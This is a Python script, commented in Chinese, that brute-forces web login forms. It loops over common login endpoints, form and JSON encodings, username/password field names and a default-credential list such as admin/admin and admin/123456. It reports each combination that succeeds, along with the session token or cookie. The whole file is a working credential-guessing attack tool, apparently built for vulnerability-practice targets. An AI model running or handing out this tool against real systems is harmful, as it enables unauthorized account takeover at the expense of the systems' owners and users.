#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""登录接口自适应爆破 v1.0 — 解决"登录格式差异"瓶颈(vul50实战13个未破项的共同根因)
自动组合: 端点 × Content-Type(form/json) × 字段名 × 凭据 → 输出成功的组合+token
用法: python login_fuzz.py <base_url> [--endpoints /login,/api/login] [--creds admin/REDACTED,...]
"""
import requests, sys, argparse

sys.stdout.reconfigure(encoding='utf-8', errors='replace')

DEFAULT_ENDPOINTS = ['/login', '/api/login', '/auth/login', '/api/auth/login', '/user/login']
DEFAULT_FIELDS = [('username', 'password'), ('user', 'pass'), ('userName', 'passWord'),
                  ('name', 'pwd'), ('account', 'password'), ('loginName', 'password')]
DEFAULT_CREDS = [('admin', 'admin'), ('admin', 'admin123'), ('admin', 'admin888'), ('admin', '123456'),
                 ('operator', '123456'), ('user', 'user123'), ('test', 'test123')]
FAIL_MARK = ['错误', '失败', '未登录', 'invalid', 'incorrect', 'wrong', '参数错误', '不能为空', '无效']
OK_MARK = ['token', 'success', '登录成功', 'logout', 'dashboard']

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('base')
    ap.add_argument('--endpoints', default=','.join(DEFAULT_ENDPOINTS))
    ap.add_argument('--creds', default='')
    ap.add_argument('--fields', default='')
    a = ap.parse_args()
    eps = [e for e in a.endpoints.split(',') if e]
    creds = [tuple(c.split(':')) for c in a.creds.split(',') if ':' in c] or DEFAULT_CREDS
    flds = [tuple(f.split(':')) for f in a.fields.split(',') if ':' in f] or DEFAULT_FIELDS
    hits = []
    for ep in eps:
        for fn, pn in flds:
            for u, p in creds:
                for fmt in ('form', 'json'):
                    s = requests.Session(); s.headers['User-Agent'] = 'Mozilla/5.0'
                    try:
                        if fmt == 'form':
                            r = s.post(a.base + ep, data={fn: u, pn: p}, timeout=8, allow_redirects=False)
                        else:
                            r = s.post(a.base + ep, json={fn: u, pn: p}, timeout=8, allow_redirects=False)
                    except Exception:
                        continue
                    body = r.text.lower()
                    if r.status_code == 405:
                        continue
                    ok = not any(m.lower() in body for m in FAIL_MARK)
                    if ok and (any(m.lower() in body for m in OK_MARK) or r.headers.get('Set-Cookie') or r.status_code in (301, 302)):
                        tk = ''
                        try:
                            j = r.json()
                            tk = str(j.get('token') or j.get('data', {}).get('token', ''))
                        except Exception:
                            pass
                        hits.append((ep, fmt, fn, u, p, r.status_code, tk[:40] or str(dict(s.cookies))[:50]))
    for h in hits:
        print(f'[HIT] {h[0]} | {h[1]} | 字段={h[2]} | {h[3]}:{h[4]} | code={h[5]} | token={h[6]}')
    if not hits:
        print('无命中: ①读登录页提示换凭据(--creds) ②加端点 ③留意验证码字段')

if __name__ == '__main__':
    main()
